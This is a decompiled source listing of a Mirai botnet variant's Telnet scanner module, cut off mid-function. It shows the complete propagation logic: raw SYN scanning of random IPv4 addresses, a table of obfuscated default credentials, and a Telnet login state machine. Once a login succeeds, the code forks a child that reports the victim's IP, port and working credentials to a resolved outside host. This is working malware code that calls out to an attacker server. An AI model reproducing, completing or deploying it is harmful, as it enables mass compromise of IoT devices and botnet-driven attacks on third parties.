/*
 * Mirai-MRX v3 — Telnet brute-force scanner & competing-malware process killer
 * Auto-extracted clean module from Ghidra decompilation (no libc/glibc noise)
 */

// ---------------------------------------------------------
// Function: scanner_init @ 000193b0
// ---------------------------------------------------------

/* WARNING: Restarted to delay deadcode elimination for space: ram */

void scanner_init(void)

{
  undefined4 uVar1;
  void *pvVar2;
  int iVar3;
  uint uVar4;
  int *piVar5;
  ssize_t sVar6;
  size_t sVar7;
  void *pvVar8;
  undefined4 uVar9;
  __pid_t _Var10;
  undefined1 *puVar11;
  byte bVar12;
  char *pcVar13;
  int *piVar14;
  uint extraout_r1;
  undefined4 *puVar15;
  int extraout_r1_00;
  void *pvVar16;
  uint uVar17;
  int iVar18;
  byte *pbVar19;
  char cVar20;
  char cVar21;
  byte bVar22;
  uint uVar23;
  int *piVar24;
  char *pcVar25;
  int *piVar26;
  int *__buf;
  int *__dest;
  size_t __n;
  int iVar27;
  uint uVar28;
  bool bVar29;
  int local_764;
  undefined1 local_741;
  int local_740;
  int local_73c;
  socklen_t local_738;
  timeval local_734;
  sockaddr local_72c;
  fd_set fStack_71c;
  fd_set local_69c;
  undefined2 local_61c;
  undefined1 local_61a;
  undefined4 local_618;
  undefined4 uStack_614;
  undefined1 local_610;
  char local_60f;
  uint local_60c;
  int local_608;
  short local_604;
  ushort local_602;
  uint local_5fc;
  byte local_5f7;
  int local_2c;
  
  local_2c = *DAT_0001a37c;
  scanner_pid = fork();
  if (0 < scanner_pid || scanner_pid == -1) {
    if (local_2c == *DAT_0001a37c) {
      return;
    }
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  LOCAL_ADDR = util_local_addr();
  rand_init();
  fake_time = time((time_t *)0x0);
  conn_table = calloc(0x80,0x120);
  pvVar16 = (void *)((int)conn_table + 0x9000);
  pvVar8 = conn_table;
  do {
    *(undefined4 *)((int)pvVar8 + 0xc) = 0;
    pvVar2 = (void *)((int)pvVar8 + 0x120);
    *(undefined4 *)((int)pvVar8 + 4) = 0xffffffff;
    pvVar8 = pvVar2;
  } while (pvVar16 != pvVar2);
  local_740 = 0x80;
  iVar3 = socket(2,3,6);
  rsck = iVar3;
  if (iVar3 != -1) {
    uVar4 = fcntl(iVar3,3,0);
    fcntl(iVar3,4,uVar4 | 0x800);
    local_740 = 1;
    iVar3 = setsockopt(rsck,0,3,&local_740,4);
    if (iVar3 == 0) {
      do {
        uVar4 = rand_next();
      } while (((uVar4 & 0xff) << 8 | uVar4 >> 8 & 0xff) < 0x400);
      scanner_rawpkt[0] = 0x45;
      scanner_rawpkt._2_2_ = 0x2800;
      scanner_rawpkt._4_2_ = rand_next();
      scanner_rawpkt._20_2_ = (undefined2)uVar4;
      scanner_rawpkt[0x20] = scanner_rawpkt[0x20] & 0xf | 0x50;
      scanner_rawpkt._8_2_ = 0x640;
      scanner_rawpkt._22_2_ = 0x1700;
      scanner_rawpkt._34_2_ = rand_next();
      scanner_rawpkt[0x21] = scanner_rawpkt[0x21] | 2;
      add_auth_entry(&DAT_0007d234,&DAT_0007d22c,10);
      add_auth_entry(&DAT_0007d234,"TKXZT",9);
      add_auth_entry(&DAT_0007d234,"CFOKL",8);
      add_auth_entry("CFOKL","CFOKL",7);
      add_auth_entry(&DAT_0007d234,&DAT_0007d24c,6);
      add_auth_entry(&DAT_0007d234,"ZOJFKRA",5);
      add_auth_entry(&DAT_0007d234,"FGDCWNV",5);
      add_auth_entry(&DAT_0007d234,&DAT_0007d264,5);
      add_auth_entry(&DAT_0007d234,&DAT_0007d270,5);
      add_auth_entry(&DAT_0007d234,&DAT_0007d278,5);
      add_auth_entry("QWRRMPV","QWRRMPV",5);
      add_auth_entry(&DAT_0007d234,&DAT_000911f0,4);
      add_auth_entry("CFOKL","RCQQUMPF",4);
      add_auth_entry(&DAT_0007d234,&DAT_0007d234,4);
      add_auth_entry(&DAT_0007d234,&DAT_0007d294,4);
      add_auth_entry(&DAT_0007d29c,&DAT_0007d29c,3);
      add_auth_entry("CFOKL",&DAT_000911f0,3);
      add_auth_entry(&DAT_0007d234,&DAT_0007d2a4,3);
      add_auth_entry("CFOKL",&DAT_0007d2ac,3);
      add_auth_entry(&DAT_0007d234,&DAT_0007d2b8,3);
      add_auth_entry("CFOKL","QOACFOKL",3);
      add_auth_entry("CFOKL",&DAT_0007d2b8,2);
      add_auth_entry(&DAT_0007d234,&DAT_0007d2cc,2);
      add_auth_entry(&DAT_0007d234,"RCQQUMPF",2);
      add_auth_entry(&DAT_0007d234,&DAT_0007d2d4,2);
      add_auth_entry(&DAT_0007d234,&DAT_0007d2dc,1);
      add_auth_entry("cFOKLKQVPCVMP","OGKLQO",1);
      add_auth_entry("QGPTKAG","QGPTKAG",1);
      add_auth_entry("QWRGPTKQMP","QWRGPTKQMP",1);
      add_auth_entry("EWGQV","EWGQV",1);
      add_auth_entry("EWGQV",&DAT_0007d294,1);
      add_auth_entry("EWGQV",&DAT_0007d294,1);
      add_auth_entry(&DAT_0007d318,"RCQQUMPF",1);
      add_auth_entry("CFOKLKQVPCVMP",&DAT_0007d2d4,1);
      add_auth_entry(&DAT_0007d2cc,&DAT_0007d2cc,1);
      add_auth_entry(&DAT_0007d24c,&DAT_0007d24c,1);
      add_auth_entry(&DAT_0007d330,&DAT_0007d330,1);
      add_auth_entry(&DAT_0007d234,&DAT_0007d338,1);
      add_auth_entry(&DAT_0007d234,&DAT_0007d340,1);
      add_auth_entry(&DAT_0007d234,&DAT_0007d348,1);
      add_auth_entry(&DAT_0007d234,"HT@XF",1);
      add_auth_entry(&DAT_0007d234,&DAT_0007d358,4);
      add_auth_entry(&DAT_0007d234,&DAT_0007d360,1);
      add_auth_entry(&DAT_0007d234,&DAT_0007d368,1);
      add_auth_entry(&DAT_0007d234,&DAT_0007d378,1);
      add_auth_entry(&DAT_0007d234,"Q[QVGO",1);
      add_auth_entry(&DAT_0007d234,&DAT_0007d390,1);
      add_auth_entry(&DAT_0007d234,"FPGCO@MZ",1);
      add_auth_entry(&DAT_0007d234,&DAT_0007d29c,1);
      add_auth_entry(&DAT_0007d234,"PGCNVGI",1);
      add_auth_entry(&DAT_0007d234,&DAT_0007d3ac,1);
      add_auth_entry("CFOKL",&DAT_0007d3b8,1);
      add_auth_entry("CFOKL",&DAT_0007d2d4,1);
      add_auth_entry("CFOKL",&DAT_0007d294,1);
      add_auth_entry("CFOKL",&DAT_0007d278,1);
      add_auth_entry("CFOKL",&DAT_0007d270,1);
      add_auth_entry("CFOKL",&DAT_0007d378,1);
      add_auth_entry("CFOKL",&DAT_0007d3c0,1);
      add_auth_entry("CFOKL",&DAT_0007d2a4,1);
      add_auth_entry("CFOKL","OGKLQO",1);
      add_auth_entry(&DAT_0007d268,&DAT_0007d268,1);
      add_auth_entry("OMVJGP","DWAIGP",1);
      do {
        pvVar8 = DAT_0001a380;
        iVar3 = fake_time;
        if (fake_time != local_764) {
          local_740 = 0;
          do {
            local_69c.fds_bits[0] = 0;
            local_69c.fds_bits[1] = 0;
            local_69c.fds_bits[2] = 0;
            local_69c.fds_bits[3] = 0;
            scanner_rawpkt._4_2_ = rand_next();
            scanner_rawpkt._12_4_ = LOCAL_ADDR;
LAB_00019fc4:
            do {
              do {
                do {
                  do {
                    while( true ) {
                      do {
                        uVar17 = rand_next();
                        uVar28 = uVar17 & 0xff;
                      } while (uVar28 == 0 || uVar28 == 0x7f);
                      if (uVar28 < 0x11) break;
                      if ((uVar28 != 0x38) &&
                         (uVar23 = (uVar17 << 0x10) >> 0x18, uVar28 != 0xc0 || uVar23 != 0xa8)) {
                        if (uVar23 < 0x10 || uVar28 != 0xac) goto LAB_00019fec;
                        if (0x1f < uVar23) {
LAB_0001a104:
                          if (1 < (uVar28 + 0x2a & 0xff)) goto LAB_0001a010;
                        }
                      }
                    }
                  } while ((2 < uVar28) && ((0x18408U >> uVar28 & 1) != 0));
                  uVar23 = (uVar17 << 0x10) >> 0x18;
LAB_00019fec:
                  if (0x3f < uVar23 && uVar28 == 100) {
                    if (0x7e < uVar23) goto LAB_0001a010;
                    goto LAB_00019fc4;
                  }
                } while (uVar28 == 0xa9 && uVar23 == 0xff);
                if (0x11 < uVar23 && uVar28 == 0xc6) {
                  if (0x13 < uVar23) goto LAB_0001a010;
                  goto LAB_00019fc4;
                }
              } while (0xdf < uVar28);
              if (0x37 < uVar28) goto LAB_0001a104;
              if (uVar28 < 0x1a) {
                if (0x10 < uVar28 - 6) break;
                uVar28 = 0x6008c0 >> uVar28;
              }
              else {
                uVar28 = 0x2000009d >> (uVar28 - 0x1a & 0xff);
              }
            } while ((uVar28 & 1) != 0);
LAB_0001a010:
            scanner_rawpkt._10_2_ = 0;
            scanner_rawpkt._16_4_ = uVar17;
            scanner_rawpkt._10_2_ = checksum_generic(pvVar8,0x14);
            scanner_rawpkt._22_2_ = 0x1309;
            scanner_rawpkt._36_2_ = 0;
            scanner_rawpkt._24_4_ = scanner_rawpkt._16_4_;
            if (0x19999998 < (local_740 * -0x33333333 + 0x19999998U >> 1 | local_740 * -0x80000000))
            {
              scanner_rawpkt._22_2_ = 0x1700;
            }
            scanner_rawpkt._36_2_ = checksum_tcpudp(pvVar8,DAT_0001a384,0x1400,0x14);
            local_69c.fds_bits[1] = scanner_rawpkt._16_4_;
            local_69c.fds_bits[0] = CONCAT22(scanner_rawpkt._22_2_,2);
            sendto(rsck,pvVar8,0x28,0x4000,(sockaddr *)&local_69c,0x10);
            local_740 = local_740 + 1;
            local_764 = iVar3;
          } while (local_740 < 0xa0);
        }
        iVar3 = 0;
        piVar5 = __errno_location();
        while( true ) {
          do {
            *piVar5 = 0;
            sVar6 = recvfrom(rsck,&local_618,0x5ea,0x4000,(sockaddr *)0x0,(socklen_t *)0x0);
            pvVar8 = conn_table;
            if ((sVar6 < 1) || (*piVar5 == 0xb)) goto LAB_00019d20;
          } while ((((sVar6 < 0x28) ||
                    ((((local_608 != LOCAL_ADDR || (local_60f != '\x06')) ||
                      (local_604 != 0x1309 && local_604 != 0x1700)) ||
                     (((uint)local_602 != (uVar4 & 0xffff) || ((local_5f7 & 0x12) != 0x12)))))) ||
                   ((local_5f7 & 5) != 0)) ||
                  (uVar17 = (local_5fc << 0x18 | (local_5fc >> 8 & 0xff) << 0x10 |
                             (local_5fc >> 0x10 & 0xff) << 8 | local_5fc >> 0x18) - 1,
                  local_60c !=
                  (uVar17 * 0x1000000 | (uVar17 >> 8 & 0xff) << 0x10 | (uVar17 >> 0x10 & 0xff) << 8
                  | uVar17 >> 0x18)));
          if (0x7f < iVar3) break;
          pvVar16 = (void *)(iVar3 * 0x120 + (int)conn_table);
          while (iVar18 = *(int *)((int)pvVar16 + 0xc), iVar18 != 0) {
            iVar3 = iVar3 + 1;
            pvVar16 = (void *)((int)pvVar16 + 0x120);
            if (iVar3 == 0x80) goto LAB_00019d20;
          }
          *(uint *)((int)pvVar16 + 0x10) = local_60c;
          *(short *)((int)pvVar16 + 0x14) = local_604;
          local_69c.fds_bits[0] = iVar18;
          local_69c.fds_bits[1] = iVar18;
          local_69c.fds_bits[2] = iVar18;
          local_69c.fds_bits[3] = iVar18;
          if (*(int *)((int)pvVar16 + 4) != -1) {
            close(*(int *)((int)pvVar16 + 4));
          }
          iVar18 = socket(2,1,0);
          *(int *)((int)pvVar16 + 4) = iVar18;
          if (iVar18 != -1) {
            *(undefined4 *)((int)pvVar16 + 0x18) = 0;
            util_zero((int)pvVar16 + 0x1c,0x100);
            iVar18 = *(int *)((int)pvVar16 + 4);
            uVar17 = fcntl(iVar18,3,0);
            fcntl(iVar18,4,uVar17 | 0x800);
            local_69c.fds_bits[1] = *(int *)((int)pvVar16 + 0x10);
            local_69c.fds_bits[0] = CONCAT22(*(undefined2 *)((int)pvVar16 + 0x14),2);
            *(int *)((int)pvVar16 + 8) = fake_time;
            *(undefined4 *)((int)pvVar16 + 0xc) = 1;
            connect(*(int *)((int)pvVar16 + 4),(sockaddr *)&local_69c,0x10);
          }
        }
LAB_00019d20:
        uVar28 = 0;
        memset(&fStack_71c,0,0x80);
        memset(&local_69c,0,0x80);
        uVar17 = 0;
        local_740 = 0;
        do {
          pvVar16 = (void *)(local_740 * 0x120 + (int)pvVar8);
          if (*(uint *)((int)pvVar16 + 0xc) < 2) {
            pvVar8 = conn_table;
            if (*(uint *)((int)pvVar16 + 0xc) != 0) {
              if (5 < (uint)(fake_time - *(int *)((int)pvVar16 + 8))) goto LAB_00019f44;
              iVar3 = __fdelt_chk(*(undefined4 *)((int)pvVar16 + 4));
              uVar23 = *(uint *)((int)pvVar16 + 4);
              if ((int)uVar28 < (int)uVar23) {
                uVar28 = uVar23;
              }
              local_69c.fds_bits[iVar3] = local_69c.fds_bits[iVar3] | 1 << (uVar23 & 0x1f);
              pvVar8 = conn_table;
            }
          }
          else if ((uint)(fake_time - *(int *)((int)pvVar16 + 8)) < 0x1f) {
            iVar3 = __fdelt_chk(*(undefined4 *)((int)pvVar16 + 4));
            uVar23 = *(uint *)((int)pvVar16 + 4);
            if ((int)uVar17 < (int)uVar23) {
              uVar17 = uVar23;
            }
            fStack_71c.fds_bits[iVar3] = fStack_71c.fds_bits[iVar3] | 1 << (uVar23 & 0x1f);
            pvVar8 = conn_table;
          }
          else {
LAB_00019f44:
            close(*(int *)((int)pvVar16 + 4));
            *(undefined4 *)((int)pvVar16 + 4) = 0xffffffff;
            if ((*(uint *)((int)pvVar16 + 0xc) < 3) ||
               (cVar20 = *(char *)((int)pvVar16 + 0x11c) + '\x01',
               *(char *)((int)pvVar16 + 0x11c) = cVar20, cVar20 == '\n')) {
              *(undefined1 *)((int)pvVar16 + 0x11c) = 0;
              *(undefined4 *)((int)pvVar16 + 0xc) = 0;
              pvVar8 = conn_table;
            }
            else {
              setup_connection_constprop_0(pvVar16);
              pvVar8 = conn_table;
            }
          }
          local_740 = local_740 + 1;
          conn_table = pvVar8;
        } while (local_740 < 0x80);
        if ((int)uVar17 < (int)uVar28) {
          uVar17 = uVar28;
        }
        local_734.tv_sec = 1;
        local_734.tv_usec = 0;
        select(uVar17 + 1,&fStack_71c,&local_69c,(fd_set *)0x0,&local_734);
        fake_time = time((time_t *)0x0);
        local_740 = 0;
        do {
          pvVar8 = conn_table;
          iVar3 = local_740 * 0x120;
          piVar26 = (int *)((int)conn_table + iVar3);
          if (piVar26[1] != -1) {
            iVar18 = __fdelt_chk();
            uVar17 = piVar26[1];
            if ((local_69c.fds_bits[iVar18] & 1 << (uVar17 & 0x1f)) != 0) {
              local_738 = 4;
              local_73c = 0;
              iVar18 = getsockopt(uVar17,1,4,&local_73c,&local_738);
              if (iVar18 != 0 || local_73c != 0) {
                close(piVar26[1]);
                *(undefined1 *)(piVar26 + 0x47) = 0;
                piVar26[1] = -1;
                piVar26[3] = 0;
                goto LAB_00019f18;
              }
              piVar26[3] = 2;
              uVar9 = rand_next();
              __aeabi_uidivmod(uVar9,auth_table_max_weight);
              if (auth_table_len < 1) {
                iVar18 = 0;
              }
              else {
                iVar27 = 0;
                iVar18 = auth_table;
                do {
                  if (((uint)*(ushort *)(iVar18 + 8) <= (extraout_r1 & 0xffff)) &&
                     ((extraout_r1 & 0xffff) < (uint)*(ushort *)(iVar18 + 10))) goto LAB_0001a8d4;
                  iVar27 = iVar27 + 1;
                  iVar18 = iVar18 + 0x10;
                } while (iVar27 != auth_table_len);
                iVar18 = 0;
              }
LAB_0001a8d4:
              *(int *)((int)pvVar8 + iVar3) = iVar18;
              uVar17 = piVar26[1];
              piVar26[6] = 0;
            }
            iVar3 = __fdelt_chk(uVar17);
            if ((fStack_71c.fds_bits[iVar3] & 1 << (piVar26[1] & 0x1fU)) != 0) {
LAB_0001a1e0:
              iVar3 = piVar26[3];
LAB_0001a1e4:
              if (iVar3 != 0) {
                __n = piVar26[6];
                __dest = piVar26 + 7;
LAB_0001a1f4:
                if (__n == 0x100) {
                  memmove(__dest,piVar26 + 0x17,0xc0);
                  piVar26[6] = 0xc0;
                }
                *piVar5 = 0;
                pcVar25 = (char *)((int)__dest + piVar26[6]);
                sVar6 = recv(piVar26[1],pcVar25,0x100 - piVar26[6],0x4000);
                if (0 < sVar6) {
                  pcVar25 = pcVar25 + -1;
                  pcVar13 = pcVar25 + sVar6;
                  do {
                    pcVar25 = pcVar25 + 1;
                    if (*pcVar25 == '\0') {
                      *pcVar25 = 'A';
                    }
                  } while (pcVar13 != pcVar25);
LAB_0001a24c:
                  __n = sVar6 + piVar26[6];
                  piVar26[6] = __n;
                  piVar26[2] = fake_time;
LAB_0001a274:
                  iVar3 = piVar26[3];
                  switch(iVar3) {
                  case 2:
                    if (0 < (int)__n) {
                      sVar7 = 0;
                      __buf = __dest;
                      do {
                        uVar1 = DAT_0007d3f8;
                        uVar9 = DAT_0007d3f4;
                        if (((char)*__buf != -1) ||
                           (piVar24 = (int *)((int)__dest + __n), piVar24 <= (int *)((int)__buf + 1)
                           )) goto LAB_0001a938;
                        cVar20 = *(char *)((int)__buf + 1);
                        piVar14 = (int *)((int)__buf + 2);
                        if (cVar20 == -1) {
                          sVar7 = sVar7 + 2;
                        }
                        else if (cVar20 == -3) {
                          local_61c = (undefined2)DAT_0007d3f0;
                          local_61a = (undefined1)((uint)DAT_0007d3f0 >> 0x10);
                          local_618 = DAT_0007d3f4;
                          uStack_614 = DAT_0007d3f8;
                          local_610 = (undefined1)DAT_0007d3fc;
                          if (piVar24 <= piVar14) goto LAB_0001a938;
                          cVar21 = *(char *)((int)__buf + 2);
                          if (cVar21 != '\x1f') {
                            if ((char)*__buf == -3) {
                              cVar20 = *(char *)((int)__buf + 1);
                              *(char *)__buf = -4;
                            }
                            else {
                              if ((char)*__buf == -5) {
                                *(char *)__buf = -3;
                              }
                              cVar20 = *(char *)((int)__buf + 1);
                            }
                            if (cVar20 != -3) goto LAB_0001a80c;
                            *(char *)((int)__buf + 1) = -4;
                            local_618 = uVar9;
                            uStack_614 = uVar1;
                            goto joined_r0x0001a914;
                          }
                          send(piVar26[1],&local_61c,3,0x4000);
                          piVar14 = (int *)((int)__buf + 3);
                          sVar7 = sVar7 + 3;
                          send(piVar26[1],&local_618,9,0x4000);
                        }
                        else {
                          if (piVar24 <= piVar14) {
LAB_0001a938:
                            if (sVar7 == 0) goto LAB_0001a1e0;
                            __n = piVar26[6];
                            break;
                          }
                          cVar21 = *(char *)((int)__buf + 2);
LAB_0001a80c:
                          if (cVar20 == -5) {
                            *(char *)((int)__buf + 1) = -3;
                          }
joined_r0x0001a914:
                          if (cVar21 == -3) {
                            *(char *)((int)__buf + 2) = -4;
                          }
                          else if (cVar21 == -5) {
                            *(char *)((int)__buf + 2) = -3;
                          }
                          sVar7 = sVar7 + 3;
                          piVar14 = (int *)((int)__buf + 3);
                          send(piVar26[1],__buf,3,0x4000);
                        }
                        __n = piVar26[6];
                        __buf = piVar14;
                      } while ((int)sVar7 < (int)__n);
                      piVar26[3] = 3;
                      goto LAB_0001a33c;
                    }
                    goto LAB_0001a1e4;
                  case 3:
                    iVar3 = __n - 1;
                    if (0 < iVar3) {
                      pbVar19 = (byte *)((int)piVar26 + __n + 0x1c);
                      do {
                        pbVar19 = pbVar19 + -1;
                        if (((*pbVar19 & 0xfb) == 0x3a) || (*pbVar19 - 0x23 < 3)) {
                          sVar7 = iVar3 + 1;
                          goto LAB_0001a6f8;
                        }
                        iVar3 = iVar3 + -1;
                      } while (iVar3 != 0);
                    }
                    sVar7 = util_memsearch(__dest,__n,&DAT_0007d3e0,4);
                    if ((sVar7 != 0xffffffff) ||
                       (sVar7 = util_memsearch(__dest,piVar26[6],"enter",5), sVar7 != 0xffffffff)) {
                      if (0 < (int)sVar7) {
LAB_0001a6f8:
                        send(piVar26[1],*(void **)*piVar26,
                             (uint)*(byte *)((undefined4 *)*piVar26 + 3),0x4000);
                        send(piVar26[1],&DAT_0007d1a0,2,0x4000);
                        __n = piVar26[6];
                        piVar26[3] = 4;
                        goto LAB_0001a33c;
                      }
LAB_0001a330:
                      if (sVar7 != 0) break;
                    }
                    goto LAB_0001a1e0;
                  case 4:
                    iVar3 = __n - 1;
                    if (0 < iVar3) {
                      pbVar19 = (byte *)((int)piVar26 + __n + 0x1c);
                      do {
                        pbVar19 = pbVar19 + -1;
                        bVar22 = *pbVar19;
                        bVar12 = bVar22 & 0xfb;
                        bVar29 = 0x39 < bVar12;
                        if (bVar12 != 0x3a) {
                          bVar29 = bVar22 != 0x23;
                        }
                        if (!bVar29 || (bVar12 == 0x3a || bVar22 == 0x24)) {
                          sVar7 = iVar3 + 1;
                          goto LAB_0001a5ec;
                        }
                        iVar3 = iVar3 + -1;
                      } while (iVar3 != 0);
                    }
                    sVar7 = util_memsearch(__dest,__n,"assword",7);
                    if (sVar7 != 0xffffffff) {
                      if ((int)sVar7 < 1) goto LAB_0001a330;
LAB_0001a5ec:
                      send(piVar26[1],*(void **)(*piVar26 + 4),(uint)*(byte *)(*piVar26 + 0xd),
                           0x4000);
                      send(piVar26[1],&DAT_0007d1a0,2,0x4000);
                      __n = piVar26[6];
                      piVar26[3] = 5;
                      goto LAB_0001a33c;
                    }
                    goto LAB_0001a1e0;
                  case 5:
                    iVar18 = __n - 1;
                    if (iVar18 < 1) goto LAB_0001a1e4;
                    pbVar19 = (byte *)((int)piVar26 + __n + 0x1c);
                    while( true ) {
                      pbVar19 = pbVar19 + -1;
                      if (((*pbVar19 & 0xfb) == 0x3a) || (*pbVar19 - 0x23 < 3)) break;
                      iVar18 = iVar18 + -1;
                      if (iVar18 == 0) goto LAB_0001a1e4;
                    }
                    sVar7 = iVar18 + 1;
                    table_unlock_val(0x15);
                    pvVar8 = (void *)table_retrieve_val(0x15,&local_738);
                    send(piVar26[1],pvVar8,local_738,0x4000);
                    send(piVar26[1],&DAT_0007d1a0,2,0x4000);
                    table_lock_val(0x15);
                    piVar26[3] = 6;
                    break;
                  case 6:
                    iVar18 = __n - 1;
                    if (iVar18 < 1) goto LAB_0001a1e4;
                    pbVar19 = (byte *)((int)piVar26 + __n + 0x1c);
                    while( true ) {
                      pbVar19 = pbVar19 + -1;
                      if (((*pbVar19 & 0xfb) == 0x3a) || (*pbVar19 - 0x23 < 3)) break;
                      iVar18 = iVar18 + -1;
                      if (iVar18 == 0) goto LAB_0001a1e4;
                    }
                    sVar7 = iVar18 + 1;
                    table_unlock_val(0x16);
                    pvVar8 = (void *)table_retrieve_val(0x16,&local_738);
                    send(piVar26[1],pvVar8,local_738,0x4000);
                    send(piVar26[1],&DAT_0007d1a0,2,0x4000);
                    table_lock_val(0x16);
                    piVar26[3] = 7;
                    break;
                  case 7:
                    iVar18 = __n - 1;
                    if (iVar18 < 1) goto LAB_0001a1e4;
                    pbVar19 = (byte *)((int)piVar26 + __n + 0x1c);
                    while( true ) {
                      pbVar19 = pbVar19 + -1;
                      if (((*pbVar19 & 0xfb) == 0x3a) || (*pbVar19 - 0x23 < 3)) break;
                      iVar18 = iVar18 + -1;
                      if (iVar18 == 0) goto LAB_0001a1e4;
                    }
                    sVar7 = iVar18 + 1;
                    table_unlock_val(0x14);
                    pvVar8 = (void *)table_retrieve_val(0x14,&local_738);
                    send(piVar26[1],pvVar8,local_738,0x4000);
                    send(piVar26[1],&DAT_0007d1a0,2,0x4000);
                    table_lock_val(0x14);
                    piVar26[3] = 8;
                    break;
                  case 8:
                    iVar18 = __n - 1;
                    if (iVar18 < 1) goto LAB_0001a1e4;
                    pbVar19 = (byte *)((int)piVar26 + __n + 0x1c);
                    while( true ) {
                      pbVar19 = pbVar19 + -1;
                      if (((*pbVar19 & 0xfb) == 0x3a) || (*pbVar19 - 0x23 < 3)) break;
                      iVar18 = iVar18 + -1;
                      if (iVar18 == 0) goto LAB_0001a1e4;
                    }
                    sVar7 = iVar18 + 1;
                    table_unlock_val(0x17);
                    pvVar8 = (void *)table_retrieve_val(0x17,&local_738);
                    send(piVar26[1],pvVar8,local_738,0x4000);
                    send(piVar26[1],&DAT_0007d1a0,2,0x4000);
                    table_lock_val(0x17);
                    piVar26[3] = 9;
                    break;
                  case 9:
                    iVar18 = __n - 1;
                    if (iVar18 < 1) goto LAB_0001a1e4;
                    pbVar19 = (byte *)((int)piVar26 + __n + 0x1c);
                    while( true ) {
                      pbVar19 = pbVar19 + -1;
                      if (((*pbVar19 & 0xfb) == 0x3a) || (*pbVar19 - 0x23 < 3)) break;
                      iVar18 = iVar18 + -1;
                      if (iVar18 == 0) goto LAB_0001a1e4;
                    }
                    sVar7 = iVar18 + 1;
                    table_unlock_val(0x18);
                    pvVar8 = (void *)table_retrieve_val(0x18,&local_738);
                    send(piVar26[1],pvVar8,local_738,0x4000);
                    send(piVar26[1],&DAT_0007d1a0,2,0x4000);
                    table_lock_val(0x18);
                    piVar26[3] = 10;
                    break;
                  case 10:
                    table_unlock_val(0x1a);
                    uVar9 = table_retrieve_val(0x1a,&local_738);
                    iVar3 = util_memsearch(__dest,piVar26[6],uVar9,local_738 - 1);
                    if (iVar3 == -1) {
                      table_lock_val(0x1a);
                      table_unlock_val(0x19);
                      uVar9 = table_retrieve_val(0x19,&local_738);
                      sVar7 = util_memsearch(__dest,piVar26[6],uVar9,local_738 - 1);
                      table_lock_val(0x19);
                      if (sVar7 != 0xffffffff) {
                        if ((int)sVar7 < 1) goto LAB_0001a330;
                        local_738 = piVar26[4];
                        puVar15 = (undefined4 *)*piVar26;
                        local_73c = CONCAT22(local_73c._2_2_,(short)piVar26[5]);
                        _Var10 = fork();
                        if (_Var10 < 1 && _Var10 != -1) {
                          iVar3 = socket(2,1,0);
                          if (iVar3 == -1) goto LAB_00019f3c;
                          table_unlock_val(0x12);
                          table_unlock_val(0x13);
                          table_retrieve_val(0x12,0);
                          puVar11 = (undefined1 *)resolv_lookup();
                          if (puVar11 != (undefined1 *)0x0) {
                            iVar18 = *(int *)(puVar11 + 4);
                            local_72c.sa_family = 2;
                            uVar9 = rand_next();
                            __aeabi_uidivmod(uVar9,*puVar11);
                            local_72c.sa_data._2_4_ = *(undefined4 *)(iVar18 + extraout_r1_00 * 4);
                            pcVar25 = (char *)table_retrieve_val(0x13,0);
                            local_72c.sa_data._0_2_ = *(undefined2 *)pcVar25;
                            resolv_entries_free(puVar11);
                            table_lock_val(0x12);
                            table_lock_val(0x13);
                            iVar18 = connect(iVar3,&local_72c,0x10);
                            if (iVar18 != -1) {
                              local_741 = 0;
                              send(iVar3,&local_741,1,0x4000);
                              send(iVar3,&local_738,4,0x4000);
                              send(iVar3,&local_73c,2,0x4000);
                              send(iVar3,puVar15 + 3,1,0x4000);
                              send(iVar3,(void *)*puVar15,(uint)*(byte *)(puVar15 + 3),0x4000);
                              send(iVar3,(void *)((int)puVar15 + 0xd),1,0x4000);
                              send(iVar3,(void *)puVar15[1],(uint)*(byte *)((int)puVar15 + 0xd),
                                   0x4000);
                            }
                            close(iVar3);
                    /* WARNING: Subroutine does not return */
                            exit(0);
                          }
                        }
                        close(piVar26[1]);
                        __n = piVar26[6];
                        piVar26[1] = -1;
                        piVar26[3] = 0;
                        goto LAB_0001a33c;
                      }
                      goto LAB_0001a1e0;
                    }
                    table_lock_val(0x1a);
                    close(piVar26[1]);
                    sVar7 = 0xffffffff;
                    piVar26[1] = -1;
                    cVar20 = (char)piVar26[0x47] + '\x01';
                    *(char *)(piVar26 + 0x47) = cVar20;
                    if (cVar20 == '\n') {
                      __n = piVar26[6];
                      *(undefined1 *)(piVar26 + 0x47) = 0;
                      piVar26[3] = 0;
                    }
                    else {
                      setup_connection_constprop_0(piVar26);
                      __n = piVar26[6];
                    }
                    goto LAB_0001a33c;
                  default:
                    goto LAB_0001ac98;
                  }
                  __n = piVar26[6];
LAB_0001a33c:
                  if ((int)__n <= (int)sVar7) {
                    sVar7 = __n;
                  }
                  __n = __n - sVar7;
                  piVar26[6] = __n;
                  memmove(__dest,(char *)((int)__dest + sVar7),__n);
                  goto LAB_0001a274;
                }
                if (sVar6 == 0) {
                  *piVar5 = 0x68;
                }
                else {
                  if (sVar6 != -1) goto LAB_0001a24c;
                  if (*piVar5 == 0xb) goto LAB_00019f18;
                }
                close(piVar26[1]);
                bVar22 = (char)piVar26[0x47] + 1;
                *(byte *)(piVar26 + 0x47) = bVar22;
                piVar26[1] = -1;
                if (bVar22 < 10) {
                  setup_connection_constprop_0(piVar26);
                }
                else {
                  *(undefined1 *)(piVar26 + 0x47) = 0;
                  piVar26[3] = 0;
                }
              }
            }
          }
LAB_00019f18:
          local_740 = local_740 + 1;
        } while (local_740 < 0x80);
      } while( true );
    }
    close(rsck);
  }
LAB_00019f3c:
                    /* WARNING: Subroutine does not return */
  exit(0);
LAB_0001ac98:
  if (iVar3 == 0) goto LAB_00019f18;
  goto LAB_0001a1f4;
}

// ---------------------------------------------------------
// Function: scanner_kill @ 0001aca4
// ---------------------------------------------------------

void scanner_kill(void)

{
  kill(scanner_pid,9);
  return;
}

// ---------------------------------------------------------
// Function: setup_connection.constprop.0 @ 000190b0
// ---------------------------------------------------------

void setup_connection_constprop_0(int param_1)

{
  int iVar1;
  uint uVar2;
  sockaddr local_24;
  int local_14;
  
  local_24.sa_family = 0;
  local_24.sa_data[0] = '\0';
  local_24.sa_data[1] = '\0';
  local_24.sa_data[2] = '\0';
  local_24.sa_data[3] = '\0';
  local_24.sa_data[4] = '\0';
  local_24.sa_data[5] = '\0';
  local_24.sa_data[6] = '\0';
  local_24.sa_data[7] = '\0';
  local_24.sa_data[8] = '\0';
  local_24.sa_data[9] = '\0';
  local_24.sa_data[10] = '\0';
  local_24.sa_data[0xb] = '\0';
  local_24.sa_data[0xc] = '\0';
  local_24.sa_data[0xd] = '\0';
  local_14 = *DAT_00019194;
  iVar1 = socket(2,1,0);
  *(int *)(param_1 + 4) = iVar1;
  if (iVar1 != -1) {
